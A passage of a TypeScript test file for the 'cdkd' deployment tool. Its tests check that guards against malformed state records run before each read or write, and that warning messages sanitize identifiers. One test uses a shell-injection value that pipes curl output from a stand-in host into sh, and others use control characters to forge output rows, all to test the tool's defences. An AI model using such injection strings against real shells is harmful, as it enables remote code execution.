      branch.indexOf('malformedRecords.length > 0'),
      'the finding is raised BELOW `options.fail`, so ScrubNeededError (exit 1, silent) fires ' +
        'first and reports "scrub found a leak" for a record scrub could not read.'
    ).toBeLessThan(branch.indexOf('if (options.fail'));

    expect(
      branch,
      'the malformed-OUTPUTS finding is not raised inside the --dry-run branch, so it never ' +
        'runs: that branch returns.'
    ).toContain('malformedOutputRecords.length > 0');
    expect(
      branch,
      'the malformed-ORPHANS finding is not raised inside the --dry-run branch, so a ' +
        '--dry-run --fail run over an unreadable orphans container exits 1 through the SILENT ' +
        'ScrubNeededError instead of naming the container (go-to-k/cdkd#3379).'
    ).toContain('malformedOrphanRecords.length > 0');
    expect(
      branch.indexOf('malformedOrphanRecords.length > 0'),
      'the orphans finding is raised BELOW `options.fail`, so ScrubNeededError fires first.'
    ).toBeLessThan(branch.indexOf('if (options.fail'));
    expect(
      branch.indexOf('malformedOutputRecords.length > 0'),
      'the outputs finding is raised BELOW `options.fail`, so ScrubNeededError (exit 1, silent) ' +
        'fires first and reports "scrub found a leak" for outputs scrub could not read.'
    ).toBeLessThan(branch.indexOf('if (options.fail'));
  });
});

const ORPHAN_READER_FILES = [
  'src/deployment/cc-create-keys.ts',
  'src/deployment/deploy-engine/deploy-flow.ts',
  'src/cli/commands/destroy-runner.ts',
  'src/cli/commands/rollback.ts',
  'src/cli/commands/scrub.ts',
  'src/cli/commands/import.ts',
  'src/cli/commands/diff-recursive.ts',
  'src/deployment/nested-child-journal.ts',
  'src/deployment/rollback-executor/journaled-orphans/foreign-holder-scan.ts',
  'src/cli/commands/refactor.ts',
] as const;

describe('the orphans container guard DOMINATES each reader (go-to-k/cdkd#3379)', () => {
  const ANCHORS: Record<string, string> = {
    'src/deployment/deploy-engine/deploy-flow.ts': 'await engine.stateBackend.saveState(',
    'src/cli/commands/destroy-runner.ts': '(state.orphans ?? []).length',
    'src/cli/commands/rollback.ts': 'orphansAfterRollback(',
    'src/cli/commands/scrub.ts': 'state.orphans ?? []',
    'src/cli/commands/import.ts': 'orphansCarriedFrom(',
    'src/cli/commands/diff-recursive.ts': 'currentState.orphans?.length',
    'src/deployment/nested-child-journal.ts': 'orphansAfterRollback(',
    'src/deployment/rollback-executor/journaled-orphans/foreign-holder-scan.ts': 'state.orphans ?? []',
    'src/deployment/cc-create-keys.ts': 'state?.orphans',
    'src/cli/commands/refactor.ts': 'Array.isArray(state.orphans)',
  };
  const SPELLINGS = [
    'refuseMalformedOrphans(',
    'refuseMalformedOrphansForDestroy(',
    'repairMalformedOrphansForReadOnly(',
    'hasReadableOrphans(',
  ];

  it.each(Object.keys(ANCHORS))('%s guards above its first container read', (file) => {
    const { src, spellings } = dominanceView(file, SPELLINGS);
    const positions = spellings.map((call) => src.indexOf(call)).filter((at) => at > -1);
    expect(
      positions.length,
      `${file} contains none of the guard spellings this fence knows about, so it would pass ` +
        `over nothing. Add the spelling to SPELLINGS, or this file stopped guarding.`
    ).toBeGreaterThan(0);
    const guardAt = Math.max(...positions);
    const anchor = ANCHORS[file]!;
    const anchorAt = src.indexOf(anchor);
    expect(
      anchorAt,
      `${file} no longer contains \`${anchor}\`; this fence's anchor is stale and it is no ` +
        `longer checking dominance.`
    ).toBeGreaterThan(-1);
    expect(
      guardAt,
      `${file} reaches \`${anchor}\` BEFORE its orphans guard, so the container is read, ` +
        `walked or written on a path the guard never covered (go-to-k/cdkd#3379).`
    ).toBeLessThan(anchorAt);
  });

  it('names every src file that reads the container, so a new reader cannot join unfenced', () => {
    const listed = [
      ...new Set(
        spawnSync('git', ['grep', '-l', 'orphans', '--', 'src'], {
          cwd: repoRoot,
          encoding: 'utf8',
        })
          .stdout.split('\n')
          .filter(Boolean)
          .map(subjectOf)
      ),
    ];
    expect(listed.length, 'the grep stopped matching; this fence is reading nothing').toBeGreaterThan(5);
    const readers = [...new Set(listed.map(asFencedPath))].filter((file) => {
      if (
        isMalformedBagSourceFile(file) ||
        file === 'src/types/state.ts' ||
        file.startsWith('src/types/state/')
      ) {
        return false;
      }
      if (file === 'src/cli/commands/diff-recursive/stack-trees.ts') return false;
      if (file === 'src/deployment/deploy-engine/rollback/adopt-orphans.ts') return false;
      if (file === 'src/deployment/deploy-engine/rollback/settle.ts') return false;
      if (file === 'src/deployment/deploy-engine.ts') return false;
      if (file === 'src/deployment/deploy-engine/state-persist.ts') return false;
      if (file === 'src/deployment/deploy-engine/execute.ts') return false;
      if (file === 'src/deployment/deploy-engine/create-over-leftover.ts') return false;
      if (file === 'src/deployment/deploy-engine/execute/rollback-after-failure.ts') return false;
      // Carries the record deploy-flow.ts already guarded, like execute.ts.
      if (file === 'src/deployment/deploy-engine/execute/pre-rollback-state.ts') return false;
      // The same record, saved after each step of the automatic rollback.
      if (file === 'src/deployment/deploy-engine/execute/rollback-step-save.ts') return false;
      // Names the copies the same record's orphans keep, so the rollback saves none of them as left.
      if (file === 'src/deployment/deploy-engine/rollback/perform.ts') return false;
      // Collects ids only, skipping a container or row of another shape.
      if (file === 'src/deployment/pending-key-holds.ts') return false;
      if (file === 'src/state/logical-id-rename.ts') return false;
      // Asks only whether the container is empty; a malformed one counts as not empty.
      if (file === 'src/state/record-holds-nothing.ts') return false;
      // Reads the records cdkd rollback and a nested child's revert already guarded.
      if (file === 'src/deployment/rollback-executor/retained-copies.ts') return false;
      return /[A-Za-z]*[Ss]tate\??\.orphans\b|orphansCarriedFrom\(|orphansAfterRollback\(/.test(code(file));
    });
    const importFamily = new Set(importSourceFiles());
    const readerKeys = new Set(readers.map((file) => (importFamily.has(file) ? IMPORT_COMMAND : file)));
    expect([...readerKeys].sort()).toEqual(Object.keys(ANCHORS).sort());
    expect(Object.keys(ANCHORS).sort()).toEqual([...ORPHAN_READER_FILES].sort());
  });

  it('the scrubStack passes run only below its guards', () => {
    const all = code(SCRUB);
    const head = code('src/cli/commands/scrub/stack.ts');
    const guards = [
      'repairMalformedResourcesForReadOnly(',
      'hasReadableResources(',
      'repairMalformedResourceEntriesForReadOnly(',
      'repairMalformedOutputsForReadOnly(',
      'hasReadableOutputs(',
      'repairMalformedOrphansForReadOnly(',
      'repairMalformedOrphanRecordsForReadOnly(',
      'hasReadableOrphans(',
      'unreadableOrphanRecords(',
    ];
    for (const pass of ['scrubStackResolvePass', 'scrubStackRewritePass']) {
      const calls = all.split(`${pass}(`).length - 1 - (all.split(`function ${pass}(`).length - 1);
      expect(calls, `${pass} must be called exactly once in the scrub source`).toBe(1);
      const callAt = head.indexOf(`${pass}(`);
      expect(callAt, `scrub/stack.ts no longer calls ${pass}`).toBeGreaterThan(-1);
      for (const guard of guards) {
        const guardAt = head.indexOf(guard);
        expect(guardAt, `scrub/stack.ts no longer calls ${guard}`).toBeGreaterThan(-1);
        expect(guardAt, `scrub/stack.ts calls ${pass} above ${guard}`).toBeLessThan(callAt);
      }
    }
    // Checked in stack.ts alone: scrub/nested.ts's guard sorts above it and hides an unguarded
    // read.
    const containerGuards: Record<string, readonly string[]> = {
      resources: [
        'repairMalformedResourcesForReadOnly(',
        'hasReadableResources(',
        'repairMalformedResourceEntriesForReadOnly(',
      ],
      outputs: ['repairMalformedOutputsForReadOnly(', 'hasReadableOutputs('],
      orphans: [
        'repairMalformedOrphansForReadOnly(',
        'repairMalformedOrphanRecordsForReadOnly(',
        'hasReadableOrphans(',
        'unreadableOrphanRecords(',
      ],
    };
    const firstRead = (container: string): number =>
      head.search(new RegExp(`[A-Za-z]*[Ss]tate\\??\\.${container}\\b`));
    expect(firstRead('resources'), 'scrub/stack.ts no longer reads state.resources').toBeGreaterThan(-1);
    for (const [container, spellings] of Object.entries(containerGuards)) {
      const readAt = firstRead(container);
      if (readAt < 0) continue;
      for (const guard of spellings) {
        expect(
          head.indexOf(guard),
          `scrub/stack.ts reads state.${container} above ${guard}`
        ).toBeLessThan(readAt);
      }
    }
  });

  it('pins the two exclusions the derivation above makes', () => {
    const renameCallers = [
      ...new Set(
        spawnSync('git', ['grep', '-l', 'applyLogicalIdRenames(', '--', 'src'], {
          cwd: repoRoot,
          encoding: 'utf8',
        })
          .stdout.split('\n')
          .filter(Boolean)
          .map(subjectOf)
      ),
    ].sort();
    expect(renameCallers).toEqual([
      'src/cli/commands/refactor-move.ts',
      'src/cli/commands/refactor.ts',
      'src/state/logical-id-rename.ts',
    ]);
    const refactorSrc = code('src/cli/commands/refactor.ts');
    expect(refactorSrc.indexOf('refuseMalformedOrphanRecords(')).toBeLessThan(
      refactorSrc.indexOf('applyLogicalIdRenames(')
    );
    const moveSrc = code('src/cli/commands/refactor-move.ts');
    const applyAt = moveSrc.indexOf('export async function applyMoveGroup(');
    expect(applyAt).toBeGreaterThan(-1);
    expect(
      moveSrc.slice(0, applyAt).split('getState(').length - 1,
      'refactor-move.ts reads state above applyMoveGroup, outside its guard'
    ).toBe(0);
    const applyBody = moveSrc.slice(applyAt);
    expect(applyBody.indexOf('refuseReadForWrite(')).toBeGreaterThan(-1);
    expect(applyBody.indexOf('refuseReadForWrite(')).toBeLessThan(
      applyBody.indexOf('applyLogicalIdRenames(')
    );
    const guardAt = moveSrc.indexOf('function refuseReadForWrite(');
    expect(guardAt).toBeGreaterThan(-1);
    expect(moveSrc.slice(guardAt, moveSrc.indexOf('\n}\n', guardAt))).toContain(
      'refuseMalformedOrphanRecords('
    );
    const finishAt = moveSrc.indexOf('export async function finishPendingMoves(');
    expect(finishAt).toBeGreaterThan(-1);
    const finishBody = moveSrc.slice(finishAt);
    expect(finishBody.indexOf('refuseReadForWrite(')).toBeLessThan(
      finishBody.indexOf('insertMovedRecords(')
    );
    expect(
      code('src/cli/commands/diff.ts') + code('src/cli/commands/diff-recursive/stack-trees.ts'),
      'diff.ts or stack-trees.ts now loads state itself, so it owes its own guard rather than inheriting ' +
        "diff-recursive's repair."
    ).not.toContain('getState(');
    const reads = (text: string): number =>
      text.split(/[A-Za-z]*[Ss]tate\??\.orphans\b|orphansCarriedFrom\(|orphansAfterRollback\(/).length - 1;
    const engine = [
      code('src/deployment/deploy-engine.ts'),
      code('src/deployment/deploy-engine/state-persist.ts'),
    ].join('\n');
    const redactAt = engine.indexOf('redactStateForPersist(this: DeployEngine, state: StackState)');
    expect(redactAt, 'redactStateForPersist moved or was renamed').toBeGreaterThan(-1);
    const redactBody = engine.slice(redactAt, engine.indexOf('\n}\n', redactAt));
    expect(reads(engine), 'the engine host no longer reads the container').toBeGreaterThan(0);
    expect(
      reads(engine),
      'deploy-engine.ts / deploy-engine/state-persist.ts read the orphans container outside ' +
        'redactStateForPersist, on a path the deploy-flow anchor does not cover: give it its ' +
        'own ANCHORS entry.'
    ).toBe(reads(redactBody));
    const flow = code('src/deployment/deploy-engine/deploy-flow.ts');
    expect(flow.split('executeDeployment(').length - 1, 'the deploy flow calls executeDeployment more than once').toBe(1);
    expect(flow.indexOf('refuseMalformedOrphans('), 'the deploy flow lost its orphans guard').toBeGreaterThan(-1);
    expect(flow.indexOf('refuseMalformedOrphans(')).toBeLessThan(flow.indexOf('executeDeployment('));
    expect(flow.indexOf('refuseMalformedOrphanRecords('), 'the deploy flow lost its row guard').toBeGreaterThan(-1);
    expect(flow.indexOf('refuseMalformedOrphanRecords(')).toBeLessThan(flow.indexOf('executeDeployment('));
    expect(
      reads(flow.slice(0, flow.indexOf('refuseMalformedOrphans('))),
      'deploy-engine/deploy-flow.ts reads the orphans container above its guard'
    ).toBe(0);
    const execCallers = spawnSync(
      'git',
      ['grep', '-l', '-e', 'executeDeployment(', '-e', 'persistStateAfterOutputFailure(', '--', 'src'],
      { cwd: repoRoot, encoding: 'utf8' }
    )
      .stdout.split('\n')
      .filter(Boolean)
      .sort();
    expect(execCallers, 'executeDeployment / persistStateAfterOutputFailure gained a caller').toEqual([
      'src/deployment/deploy-engine/deploy-flow.ts',
      'src/deployment/deploy-engine/execute.ts',
    ]);
    const execute = code('src/deployment/deploy-engine/execute.ts');
    const executeFnBody = (name: string): string => {
      const at = execute.indexOf(`async function ${name}(`);
      expect(at, `${name} moved or was renamed`).toBeGreaterThan(-1);
      return execute.slice(at, execute.indexOf('\n}\n', at));
    };
    expect(reads(execute), 'execute.ts no longer reads the container').toBeGreaterThan(0);
    expect(
      reads(execute),
      'deploy-engine/execute.ts reads the orphans container outside executeDeployment / ' +
        'persistStateAfterOutputFailure: give that path its own ANCHORS entry.'
    ).toBe(reads(executeFnBody('executeDeploymentBody')) + reads(executeFnBody('persistStateAfterOutputFailure')));
    const failure = code('src/deployment/deploy-engine/execute/rollback-after-failure.ts');
    const failureAt = failure.indexOf('export async function rollbackFailedDeploy(');
    expect(failureAt, 'rollbackFailedDeploy moved or was renamed').toBeGreaterThan(-1);
    const failureBody = failure.slice(failureAt, failure.indexOf('\n}\n', failureAt));
    expect(reads(failure), 'execute/rollback-after-failure.ts no longer reads the container').toBeGreaterThan(0);
    expect(
      reads(failure),
      'execute/rollback-after-failure.ts reads the orphans container outside rollbackFailedDeploy: ' +
        'give that path its own ANCHORS entry.'
    ).toBe(reads(failureBody));
    const failureCallers = spawnSync('git', ['grep', '-l', '-e', 'rollbackFailedDeploy(', '--', 'src'], {
      cwd: repoRoot,
      encoding: 'utf8',
    })
      .stdout.split('\n')
      .filter(Boolean)
      .sort();
    expect(failureCallers, 'rollbackFailedDeploy gained a caller').toEqual([
      'src/deployment/deploy-engine/execute.ts',
      'src/deployment/deploy-engine/execute/rollback-after-failure.ts',
    ]);
    expect(
      executeFnBody('executeDeploymentBody').split('rollbackFailedDeploy(').length - 1,
      'executeDeployment no longer calls rollbackFailedDeploy exactly once'
    ).toBe(1);
    expect(
      execute.split('rollbackFailedDeploy(').length - 1,
      'execute.ts calls rollbackFailedDeploy outside executeDeployment'
    ).toBe(1);
    const rollback = code('src/deployment/deploy-engine/rollback/adopt-orphans.ts');
    const fnAt = rollback.indexOf('export async function adoptRollbackOrphans(');
    expect(fnAt, 'adoptRollbackOrphans moved or was renamed').toBeGreaterThan(-1);
    const fnEnd = rollback.indexOf('\n}\n', fnAt);
    expect(fnEnd, 'the end of adoptRollbackOrphans was not found').toBeGreaterThan(fnAt);
    const fnBody = rollback.slice(fnAt, fnEnd);
    const settle = code('src/deployment/deploy-engine/rollback/settle.ts');
    const settleAt = settle.indexOf('export async function settleJournalAfterSuccess(');
    expect(settleAt, 'settleJournalAfterSuccess moved or was renamed').toBeGreaterThan(-1);
    const settleBody = settle.slice(settleAt, settle.indexOf('\n}\n', settleAt));
    const childRead = settleBody.indexOf('childState?.orphans');
    expect(childRead, 'the nested child read moved').toBeGreaterThan(-1);
    expect(settleBody.indexOf('hasReadableOrphans(childRecord)'), 'the child read lost its guard').toBeGreaterThan(-1);
    expect(settleBody.indexOf('hasReadableOrphans(childRecord)')).toBeLessThan(childRead);
    expect(reads(rollback), 'deploy-engine/rollback/adopt-orphans.ts no longer reads the container').toBeGreaterThan(0);
    expect(reads(settle), 'deploy-engine/rollback/settle.ts no longer reads the container').toBeGreaterThan(0);
    expect(
      reads(rollback),
      'deploy-engine/rollback/adopt-orphans.ts reads the orphans container outside adoptRollbackOrphans, ' +
        'on a path the engine anchor does not cover: give it its own ANCHORS entry.'
    ).toBe(reads(fnBody));
    expect(
      reads(settle),
      'deploy-engine/rollback/settle.ts reads the orphans container outside settleJournalAfterSuccess, ' +
        'on a path the engine anchor does not cover: give it its own ANCHORS entry.'
    ).toBe(reads(settleBody));
    const settleCallers = [
      ...new Set(
        spawnSync('git', ['grep', '-l', 'settleJournalAfterSuccess(', '--', 'src'], {
          cwd: repoRoot,
          encoding: 'utf8',
        })
          .stdout.split('\n')
          .filter(Boolean)
          .map(subjectOf)
      ),
    ].sort();
    expect(settleCallers, 'settleJournalAfterSuccess gained a caller outside the deploy flow').toEqual([
      'src/deployment/deploy-engine/deploy-flow.ts',
      'src/deployment/deploy-engine/rollback/settle.ts',
    ]);
    expect(
      settle.split('settleJournalAfterSuccess(').length - 1,
      'deploy-engine/rollback/settle.ts calls settleJournalAfterSuccess itself, outside the deploy flow'
    ).toBe(1);
    expect(flow.indexOf('settleJournalAfterSuccess('), 'the deploy flow lost its success settle').toBeGreaterThan(-1);
    expect(flow.indexOf('refuseMalformedOrphans(')).toBeLessThan(flow.indexOf('settleJournalAfterSuccess('));
    const callers = spawnSync('git', ['grep', '-l', 'adoptRollbackOrphans(', '--', 'src'], {
      cwd: repoRoot,
      encoding: 'utf8',
    })
      .stdout.split('\n')
      .filter(Boolean)
      .sort();
    expect(callers, 'adoptRollbackOrphans gained a caller outside the engine').toEqual([
      'src/deployment/deploy-engine/deploy-flow.ts',
      'src/deployment/deploy-engine/rollback/adopt-orphans.ts',
    ]);
    expect(
      rollback.split('adoptRollbackOrphans(').length - 1,
      'deploy-engine/rollback/adopt-orphans.ts calls adoptRollbackOrphans itself, outside the engine guard'
    ).toBe(1);
    expect(
      code('src/deployment/deploy-engine/deploy-flow.ts').split('adoptRollbackOrphans(').length - 1,
      'the engine calls adoptRollbackOrphans more than once; each call owes the ROW anchor'
    ).toBe(1);
  });
});

describe('the orphans ROW guard DOMINATES each row walk (go-to-k/cdkd#3500)', () => {
  const ROW_ANCHORS: Record<string, string> = {
    'src/deployment/deploy-engine/deploy-flow.ts': 'await adoptRollbackOrphans(',
    'src/cli/commands/destroy-runner.ts': 'announceOrphansAndConfirm(',
    'src/cli/commands/rollback.ts': 'orphansAfterRollback(',
    'src/cli/commands/import.ts': 'orphansCarriedFrom(',
    'src/cli/commands/scrub.ts': 'record.state.properties',
    'src/cli/commands/diff-recursive.ts': 'options.previewOrphanAdoption(',
    'src/deployment/nested-child-journal.ts': 'orphansAfterRollback(',
    'src/deployment/rollback-executor/journaled-orphans/foreign-holder-scan.ts': 'state.orphans ?? []',
    'src/deployment/cc-create-keys.ts': 'state?.orphans',
    'src/cli/commands/refactor.ts': 'Array.isArray(state.orphans)',
  };
  /** The `(` makes each a CALL; without it the import line satisfies the dominance check. */
  const ROW_SPELLINGS = [
    'refuseMalformedOrphanRecords(',
    'refuseMalformedOrphanRecordsForDestroy(',
    'repairMalformedOrphanRecordsForReadOnly(',
    'unreadableOrphanRecords(',
    'unpreviewableOrphanRecords(',
    // The leading space is needed: `unpreviewableOrphanRecords(` contains this spelling.
    ' previewableOrphanRecords(',
  ];

  /** Files owing more than one call list each: `Math.max` alone would not notice one being deleted. */
  const ROW_BOTH_ARMS: Record<string, readonly string[]> = {
    'src/cli/commands/scrub.ts': [
      'repairMalformedOrphanRecordsForReadOnly(',
      'unreadableOrphanRecords(',
    ],
    'src/cli/commands/diff-recursive.ts': [
      ' previewableOrphanRecords(',
      'unpreviewableOrphanRecords(',
    ],
  };

  /**
   * Calls are told apart by argument and anchored separately, so neither guard can be deleted or
   * moved.
   */
  const ROW_PER_CALL_ANCHORS: Record<string, ReadonlyArray<readonly [string, string]>> = {
    'src/cli/commands/destroy-runner/preflight.ts': [
      [
        // The needle includes the call's exact line break and indentation.
        'refuseMalformedOrphanRecordsForDestroy(\n        recheck.state,',
        '(recheck.state.orphans ?? []).length',
      ],
    ],
  };

  it.each(Object.keys(ROW_ANCHORS))('%s guards above its first ROW walk', (file) => {
    const { src, spellings } = dominanceView(file, ROW_SPELLINGS);
    const positions = spellings.map((call) => src.indexOf(call)).filter((at) => at > -1);
    expect(
      positions.length,
      `${file} contains none of the ROW guard spellings this fence knows about, so it would ` +
        `pass over nothing. Add the spelling to ROW_SPELLINGS, or this file stopped guarding ` +
        `the rows.`
    ).toBeGreaterThan(0);
    const guardAt = Math.max(...positions);
    const anchor = ROW_ANCHORS[file]!;
    const anchorAt = src.indexOf(anchor);
    expect(
      anchorAt,
      `${file} no longer contains \`${anchor}\`; this fence's anchor is stale and it is no ` +
        `longer checking dominance.`
    ).toBeGreaterThan(-1);
    expect(
      guardAt,
      `${file} reaches \`${anchor}\` BEFORE its orphan-ROW guard, so a record no reader can use ` +
        `is walked, reported or written on a path the guard never covered ` +
        `(go-to-k/cdkd#3500).`
    ).toBeLessThan(anchorAt);
  });

  it.each(Object.keys(ROW_BOTH_ARMS))('%s keeps EVERY row call it owes', (file) => {
    const src = code(file);
    for (const call of ROW_BOTH_ARMS[file]!) {
      expect(
        src.includes(call),
        `${file} no longer calls \`${call}\`. It owes more than one row call — two dispositions, ` +
          `or a GUARD plus its DIAGNOSIS — and the dominance check above cannot see one of them ` +
          `go, since a sibling's position satisfies it. See ROW_BOTH_ARMS for which pair and why.`
      ).toBe(true);
    }
  });

  it.each(Object.keys(ROW_PER_CALL_ANCHORS))('%s guards each row read separately', (file) => {
    const src = strippedModule(file);
    for (const [call, anchor] of ROW_PER_CALL_ANCHORS[file]!) {
      const callAt = src.indexOf(call);
      expect(
        callAt,
        `${file} no longer contains \`${call}\`. Each of its row reads owes its own guard — the ` +
          `other one's call cannot stand in for it, since they read different objects on ` +
          `different paths.`
      ).toBeGreaterThan(-1);
      const anchorAt = src.indexOf(anchor);
      expect(
        anchorAt,
        `${file} no longer contains \`${anchor}\`; this fence's anchor is stale.`
      ).toBeGreaterThan(-1);
      expect(
        callAt,
        `${file} reaches \`${anchor}\` BEFORE the guard that protects it, so that read is ` +
          `walked or acted on unguarded (go-to-k/cdkd#3500).`
      ).toBeLessThan(anchorAt);
    }
  });

  it('the ROW population is exactly the CONTAINER population', () => {
    expect([...Object.keys(ROW_ANCHORS)].sort()).toEqual([...ORPHAN_READER_FILES].sort());
  });
});

describe('isReadableBag is the ONE predicate (issue go-to-k/cdkd#3187)', () => {
  /**
   * Verdicts are literals on purpose: comparing with `hasReadableResources` is true by
   * construction.
   */
  const READABLE: ReadonlyArray<readonly [string, unknown, boolean]> = [
    ...UNREADABLE.map(([label, value]) => [label, value, false] as const),
    ['a boolean', true, false],
    ['an empty object', {}, true],
    ['a populated object', { A: 1 }, true],
  ];

  it('answers the plain-object question for every shape', () => {
    for (const [label, value, expected] of READABLE) {
      expect(isReadableBag(value), label).toBe(expected);
    }
  });

  it('and hasReadableResources still delegates to it, so the two cannot drift', () => {
    for (const [label, value] of READABLE) {
      expect(hasReadableResources(state(value)), label).toBe(isReadableBag(value));
    }
  });
});

describe('the rendered-container warning (issue go-to-k/cdkd#3187)', () => {
  const CONTAINERS: readonly RenderedStateContainer[] = [
    'outputs',
    'skippedOutputs',
    'attributes',
    'properties',
  ];

  it('renders both identifiers exactly as its sibling messages do, and ends on the command', () => {
    const evil = "a'; curl http://x|sh; echo '";
    const w = malformedRenderedContainersWarning(evil, 'us-east-1', ['outputs']);
    const sibling = malformedResourcesWarning(evil, 'us-east-1');

    const start = w.indexOf('cdkd state show ');
    expect(start).toBeGreaterThan(-1);
    const command = w.slice(start);
    expect(command.endsWith('--json')).toBe(true);

    expect(sibling).toContain(command);
    expect(command).not.toContain(`show ${evil} `);
  });

  it('keeps a control-bearing identifier on ONE line, so it cannot forge a row', () => {
    const w = malformedRenderedContainersWarning(
      `Evil${String.fromCharCode(0x1b)}[31m\nStack: Decoy`,
      'us-east-1',
      ['outputs']
    );
    expect(w.split('\n')).toHaveLength(1);
    expect(w).not.toContain(String.fromCharCode(0x1b));
  });

  it('renders an identifier that sanitizes to EMPTY as a placeholder', () => {
    // Built from escapes: a raw control byte makes `grep` and `rg` treat this file as binary.
    const controlOnly = String.fromCharCode(0x00, 0x01);
    const w = malformedRenderedContainersWarning(controlOnly, 'us-east-1', ['outputs']);
    expect(w).toContain(UNRENDERABLE);
  });

  it('names the containers in the order it was given, quoted', () => {
    const w = malformedRenderedContainersWarning('S', 'us-east-1', CONTAINERS);
    expect(w).toContain(`'outputs', 'skippedOutputs', 'attributes', 'properties'`);
  });

  it('sanitizes a container NAME too, so the closed union is not the only guard', () => {
    const forged = `x\nStack: Decoy` as RenderedStateContainer;
    const w = malformedRenderedContainersWarning('S', 'us-east-1', [forged]);
    expect(w.split('\n')).toHaveLength(1);
    expect(w).toContain(`'x Stack: Decoy'`);
  });

  it('floors a name that sanitizes to EMPTY and caps a multi-kilobyte one', () => {
    const empty = malformedRenderedContainersWarning('S', 'us-east-1', [
      String.fromCharCode(0x00, 0x01) as RenderedStateContainer,
    ]);
    expect(empty).toContain(`'${UNRENDERABLE}'`);

    const long = malformedRenderedContainersWarning('S', 'us-east-1', [
      'q'.repeat(5000) as RenderedStateContainer,
    ]);
    expect(long).toContain(`'${'q'.repeat(128)}...'`);
    expect(long.length).toBeLessThan(1000);
  });
});

describe('cdkd import guards a malformed record before it hands off (#5835 split)', () => {
  const COMMAND = 'src/cli/commands/import/command.ts';
  const GUARDS = [
    'refuseMalformedState(',
    'refuseMalformedResourceEntriesForImport(',
    'refuseMalformedOutputs(',
    'refuseMalformedOrphans(',
    'refuseMalformedOrphanRecords(',
  ];
  const offsets = (src: string, needle: string): number[] => {
    const out: number[] = [];
    for (let i = src.indexOf(needle); i !== -1; i = src.indexOf(needle, i + 1)) out.push(i);
    return out;
  };

  it.each(GUARDS)('%s runs in importCommand, above runLockedImport(', (guard) => {
    const src = strippedFile(COMMAND);
    const handoff = offsets(src, 'runLockedImport(');
    expect(handoff, 'import/command.ts no longer hands off through runLockedImport(').toHaveLength(1);
    const calls = offsets(src, guard);
    expect(calls.length, `${guard} is no longer called in ${COMMAND}`).toBeGreaterThan(0);
    for (const at of calls) {
      expect(at, `${guard} sits below the runLockedImport hand-off`).toBeLessThan(handoff[0]!);
    }
    for (const file of importSourceFiles().filter((f) => f !== COMMAND)) {
      expect(strippedFile(file).includes(guard), `${guard} is called in ${file}`).toBe(false);
    }
  });
});

describe('write-capable commands refuse; read-only ones repair', () => {
  const REFUSE = [
    'src/cli/commands/scrub.ts',
    'src/cli/commands/import.ts',
    'src/cli/commands/orphan.ts',
    'src/cli/commands/rollback.ts',
    'src/deployment/deploy-engine/deploy-flow.ts',
    'src/cli/commands/destroy-runner.ts',
  ];
  const REPAIR = ['src/cli/commands/diff-recursive.ts'];

  const RESOURCES_REFUSAL_SPELLINGS = [
    'refuseMalformedState(',
    'refuseMalformedResourcesForDestroy(',
    'refuseMalformedResourcesForDeploy(',
    'refuseMalformedResourcesForExport(',
  ];

  it('every refusal the module exports is classified into exactly one class', () => {
    const moduleSrc = familyCode();
    const exported = [...moduleSrc.matchAll(/export function (refuseMalformed\w*)\(/g)].map(
      (m) => `${m[1]!}(`
    );
    expect(exported.length, 'the grep stopped matching; this fence is reading nothing').toBe(24);

    const outputs = exported.filter((n) => /Outputs\(|Outputs[A-Z]/.test(n));
    const properties = exported.filter((n) => n.includes('ResourceProperties'));
    const entries = exported.filter((n) => n.includes('ResourceEntries'));
    expect([...entries].sort()).toEqual([
      'refuseMalformedResourceEntries(',
      'refuseMalformedResourceEntriesForDeploy(',
      'refuseMalformedResourceEntriesForDestroy(',
      'refuseMalformedResourceEntriesForImport(',
      'refuseMalformedResourceEntriesForImportSave(',
      'refuseMalformedResourceEntriesForOrphan(',
    ]);
    const attributes = exported.filter((n) => n.includes('ResourceAttributes'));
    expect(attributes).toEqual(['refuseMalformedResourceAttributesForOrphan(']);
    const orphans = exported.filter((n) => n.startsWith('refuseMalformedOrphan'));
    expect([...orphans].sort()).toEqual([
      'refuseMalformedOrphanRecords(',
      'refuseMalformedOrphanRecordsForDestroy(',
      'refuseMalformedOrphans(',
      'refuseMalformedOrphansForDestroy(',
      'refuseMalformedOrphansForOrphan(',
    ]);
    const resources = exported.filter(
      (n) =>
        !outputs.includes(n) &&
        !properties.includes(n) &&
        !entries.includes(n) &&
        !attributes.includes(n) &&
        !orphans.includes(n)
    );
    expect(outputs.sort()).toEqual([...REFUSAL_SPELLINGS].sort());
    expect([...properties].sort()).toEqual([
      'refuseMalformedResourceProperties(',
      'refuseMalformedResourcePropertiesForDestroy(',
      'refuseMalformedResourcePropertiesForDrift(',
      'refuseMalformedResourcePropertiesForExport(',
      'refuseMalformedResourcePropertiesForOrphan(',
    ]);
    expect(
      [...resources].sort(),
      'a `resources` refusal exists that RESOURCES_REFUSAL_SPELLINGS does not name, so every ' +
        'dominance check below would pass over nothing for a file refusing through it.'
    ).toEqual([...RESOURCES_REFUSAL_SPELLINGS].sort());
  });

  it('cdkd state orphan reads no resources bag, so the destroy refusal may point at it', () => {
    const src = code('src/cli/commands/state/orphan.ts');
    const at = src.indexOf('async function stateOrphanCommand');
    expect(at, 'stateOrphanCommand was renamed; this fence is reading nothing').toBeGreaterThan(-1);
    const body = src.slice(at, src.indexOf('\nfunction ', at + 1));
    expect(
      body.includes('.resources'),
      'cdkd state orphan now reads the resources bag, so the destroy refusal must stop naming ' +
        'it as the supported way to drop a record whose bag is unreadable.'
    ).toBe(false);
  });

  const FIRST_DEREF: Record<string, string> = {
    'src/cli/commands/scrub.ts': 'Object.entries(state.resources',
    'src/cli/commands/import.ts': 'hasOwnProperty.call(existingState.resources',
    'src/cli/commands/orphan.ts': 'orphanableIds(state)',
    'src/cli/commands/rollback.ts': 'recordsToReplay(baseState)',
    'src/deployment/deploy-engine/deploy-flow.ts': 'Object.keys(currentState.resources).length',
    'src/cli/commands/destroy-runner.ts': 'Object.keys(state.resources).length',
  };

  for (const file of REFUSE) {
    it(`${file} REFUSES — it can saveState`, () => {
      const src = code(file);
      const refuses =
        RESOURCES_REFUSAL_SPELLINGS.some((call) => src.includes(call)) ||
        (src.includes('hasReadableResources(') && src.includes('malformedStateRefusalMessage('));
      expect(
        refuses,
        `${file} calls saveState, so a malformed record must be refused, not repaired: saving ` +
          `over it would replace the evidence with a well-formed empty bag permanently. Call ` +
          `refuseMalformedState(), or branch on hasReadableResources() and raise your own ` +
          `class around malformedStateRefusalMessage().`
      ).toBe(true);
      if (file !== 'src/cli/commands/scrub.ts') {
        expect(
          src.includes('repairMalformedResourcesForReadOnly'),
          `${file} repairs a malformed resources bag but can also WRITE state.`
        ).toBe(false);
      } else {
